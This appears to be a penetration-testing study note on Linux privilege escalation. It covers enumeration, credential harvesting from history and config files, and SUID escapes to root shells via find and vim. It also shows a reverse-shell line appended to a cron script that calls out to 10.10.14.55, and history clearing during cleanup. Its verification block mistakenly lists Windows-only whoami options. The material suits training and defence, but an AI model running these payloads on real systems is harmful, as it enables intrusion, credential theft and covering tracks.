# Linux Services & Internals Enumeration — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** Initial access is achieved, and you need to map the system's operational state to identify privilege escalation vectors.
>
> **FLOW:** ENUMERATE → PRIORITIZE VECTORS → HARVEST CREDS / EXPLOIT → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `ps aux` → `crontab -l` → `find / -perm -4000` → `history` → `/etc/` configs
>
> **GOAL:** Identify misconfigurations, hardcoded credentials, vulnerable services, or weak permissions to escalate to `root` or another privileged user.

---

## 🎯 OBJECTIVE

Conduct deep enumeration of running services, internal processes, user activities, and system internals. This phase reveals the operational heartbeat of the system, identifying running processes, user activities, and system configurations that can be leveraged for privilege escalation or lateral movement.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive automated enumeration (if available)
linpeas.sh -a

# Custom quick enumeration script
./enumerate_internals.sh
```

## Manual

### Network & User Activity
```bash
# Network interfaces and routing (pivot opportunities)
ip a
cat /etc/hosts
cat /proc/net/tcp /proc/net/udp

# User login history and current sessions
w
who
lastlog
last

# Command history investigation
history
cat /home/*/.bash_history 2>/dev/null
cat /root/.bash_history 2>/dev/null
history | grep -iE "pass|key|secret|sudo|su|mysql|ssh"
```

### Scheduled Tasks & Automation
```bash
# System and user cron jobs
cat /etc/crontab
ls -la /etc/cron.* /etc/cron.d/
crontab -l
ls -la /var/spool/cron/crontabs/

# Systemd timers
systemctl list-timers --all
```

### Process & Service Analysis
```bash
# All running processes, filtered by privilege
ps aux | grep root
ps aux | grep www-data

# Process tree and listening sockets
pstree -p
ss -tulpn
systemctl list-units --type=service

# Deep process investigation
find /proc -name cmdline -exec cat {} \; 2>/dev/null | tr " " "\n"
cat /proc/*/maps 2>/dev/null | grep -E "(rwx|rw-)" | head
```

### Configuration & File System Discovery
```bash
# Configuration files and databases
find / -type f \( -name "*.conf" -o -name "*.config" \) -exec ls -l {} \; 2>/dev/null
find /var/www /etc -name "*config*" -o -name "*sql*" -o -name "*db*" 2>/dev/null

# Recently modified or large files
find / -type f -mtime -1 2>/dev/null | head -20
find / -type f -size +50M 2>/dev/null

# Writable scripts and SUID/SGID binaries
find / -type f -name "*.sh" -writable 2>/dev/null
find / -type f \( -perm -4000 -o -perm -2000 \) 2>/dev/null
```

### Available Tools Assessment
```bash
# Compilers, interpreters, and network tools
which gcc g++ python python3 perl ruby netcat nc curl wget socat strace ltrace
dpkg -l | grep -E "(python|perl|ruby|gcc|netcat)"
```

> [!CHECK]  
> **High-Value Targets to Identify:**
> - **Active admin sessions:** Potential for credential stealing or session hijacking.
> - **Vulnerable services:** Running as root with known CVEs.
> - **Scheduled tasks:** Cron jobs or timers with misconfigurations or writable paths.
> - **Config files:** Containing plaintext passwords, API keys, or database credentials.
> - **Development tools:** Compilers available for building local exploits.

---

# 🧭 02 — DECISION TREE

```text
                     ENUMERATION COMPLETE
                          │
                          ▼
                 Review findings and prioritize:
                          │
        ┌─────────────────┼─────────────────┐
        ▼                 ▼                 ▼
   Credentials in      Root Process       Writable Cron/
   History/Configs?    Vulnerable?        Script found?
        │                 │                 │
       YES               YES               YES
        │                 │                 │
        ▼                 ▼                 ▼
   Harvest & Use     Check CVE /       Inject Payload /
   Credentials       Analyze (strace)  Hijack Execution
        │                 │                 │
        └─────────────────┼─────────────────┘
                          ▼
                 SUID/SGID or Weak 
                 Permissions found?
                          │
                         YES
                          │
                          ▼
                 Cross-reference GTFOBins
                          │
                          ▼
                        ROOT
```

---

# 💥 03 — EXPLOITATION (Actionable Vectors)

## Attack Vector 1 — Credential Harvesting

> [!WHEN]  
> Enumeration reveals plaintext credentials in history files, configuration files, or environment variables.

### CHECK

```bash
# Search history for sensitive terms
grep -iE "pass|pwd|key|secret|mysql" /home/*/.bash_history 2>/dev/null

# Search config files for passwords
grep -rnw '/etc/' -e 'password' -e 'passwd' -e 'secret' 2>/dev/null
```

### EXPLOIT

```bash
# Use harvested credentials to switch users or access services
su - admin_user
# OR
mysql -u root -p'<harvested_password>'
```

### VERIFY

```bash
id
whoami
```

---

## Attack Vector 2 — Process & Service Exploitation

> [!WHEN]  
> A service is running as `root` with a known vulnerability, or a custom binary exhibits unsafe behavior.

### CHECK

```bash
# Identify root processes
ps aux | grep "^root" | grep -v "^\["

# Analyze custom binary behavior
strace -f /opt/custom_service 2>&1 | grep -iE "open|exec|chmod"
ltrace /opt/custom_service 2>/dev/null
```

### EXPLOIT

```bash
# If vulnerable version found (e.g., Screen 4.5.0)
searchsploit <service_name> <version>
# Compile and execute the targeted exploit

# If unsafe command execution in custom binary
# Manipulate inputs, PATH, or environment variables to hijack execution
```

### VERIFY

```bash
id
```

---

## Attack Vector 3 — Scheduled Task Hijacking

> [!WHEN]  
> A cron job or systemd timer executes a script that is writable by the current user, or runs in a writable directory.

### CHECK

```bash
# Check permissions of scripts executed by cron
ls -la /opt/backup.sh
cat /etc/crontab
```

### EXPLOIT

```bash
# Backup original script
cp /opt/backup.sh /tmp/backup.sh.bak

# Append reverse shell or SUID creation payload
echo 'bash -i >& /dev/tcp/10.10.14.55/443 0>&1' >> /opt/backup.sh

# Wait for execution, or trigger manually if possible
```

### VERIFY

```bash
# Check listener for incoming connection
# OR check for new SUID binary: ls -la /tmp/rootbash
```

---

## Attack Vector 4 — File System & Permission Abuse

> [!WHEN]  
> SUID/SGID binaries are present, or critical files/directories are world-writable.

### CHECK

```bash
# Find SUID binaries
find / -type f -perm -4000 2>/dev/null

# Check for GTFOBins candidates
for bin in $(find / -type f -perm -4000 2>/dev/null | xargs -I {} basename {}); do
    echo "Check GTFOBins for: $bin"
done
```

### EXPLOIT

```bash
# If 'find' is SUID
/usr/bin/find . -exec /bin/bash -p \; -quit

# If 'vim' is SUID
/usr/bin/vim -c ':!/bin/bash -p'
```

### VERIFY

```bash
id
```

---

# 🧪 04 — VERIFICATION

After exploitation or credential harvesting:

```bash
id
whoami
whoami /groups
whoami /priv
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` or the target privileged user.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore modified files, remove uploaded tools, and clear evidence of enumeration where the engagement requires cleanup.

### Remove Uploaded Tools

```bash
rm -f /tmp/linpeas.sh /tmp/exploit /tmp/exploit.c
rm -f /tmp/backup.sh.bak
```

### Restore Modified Scripts

```bash
# If a cron script was modified
cp /tmp/backup.sh.bak /opt/backup.sh
rm /tmp/backup.sh.bak
```

### Clear History (if modified)

```bash
# Remove specific lines from history or clear it
history -c
history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX INTERNALS ENUMERATION
│
├── Credentials in history/configs?
│      └── YES → Harvest → su / mysql / ssh
│
├── Root process vulnerable or custom?
│      └── YES → Check CVE / strace / ltrace
│
├── Cron job / Systemd timer writable?
│      └── YES → Inject payload → Wait for execution
│
├── SUID/SGID binary present?
│      └── YES → Cross-reference GTFOBins → Execute escape
│
└── Writable directories in PATH?
       └── YES → PATH Hijacking
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Network interfaces|`ip a`|
|Current users|`w` / `who`|
|User history|`cat /home/*/.bash_history`|
|Search history for creds|`history \| grep -iE "pass\|key\|secret"`|
|Root processes|`ps aux \| grep "^root" \| grep -v "^\["`|
|Listening ports|`ss -tulpn`|
|System cron jobs|`cat /etc/crontab` / `ls -la /etc/cron.d/`|
|Systemd timers|`systemctl list-timers --all`|
|SUID binaries|`find / -type f -perm -4000 2>/dev/null`|
|Writable scripts|`find / -type f -name "*.sh" -writable 2>/dev/null`|
|Recent files|`find / -type f -mtime -1 2>/dev/null`|
|Available tools|`which gcc python python3 netcat curl wget`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Enumeration Activity|Detection|Mitigation|
|---|---|---|
|Mass File Searching (`find`)|High volume of `find` or `grep` processes in audit logs|Monitor for anomalous process execution patterns|
|History File Access|File access alerts on `/home/*/.bash_history`|Restrict history file permissions; use centralized logging|
|Process Tracing (`strace`/`ltrace`)|Auditd rules monitoring `ptrace` system calls|Disable `ptrace` for unprivileged users via YAMA|
|Cron Modification|File Integrity Monitoring (FIM) on `/etc/cron*`|Strict permissions (`chmod 600`) on cron directories|
|SUID Exploitation|Unexpected shell spawns from SUID binaries|Remove unnecessary SUID bits; use `sudo` with strict rules|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the system is running."**
> 
> The vulnerability is **the operational artifacts left behind: hardcoded credentials, overly permissive automation, vulnerable root services, and misconfigured file permissions.**

> [!TLDR]  
> **1. Enumerate broadly (Network, Users, Processes, Cron, Files) → 2. Prioritize high-value targets (Creds, Root Processes, Writable Cron, SUID) → 3. Exploit the weakest link → 4. Verify privilege → 5. Clean up artifacts.**

> [!WARNING]  
> **Avoid noisy enumeration in production environments.** Commands like `find / -type f` can generate significant disk I/O and trigger alerts. Prioritize targeted searches (e.g., `find /etc /home /opt`) and use automated tools like `linpeas` judiciously.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

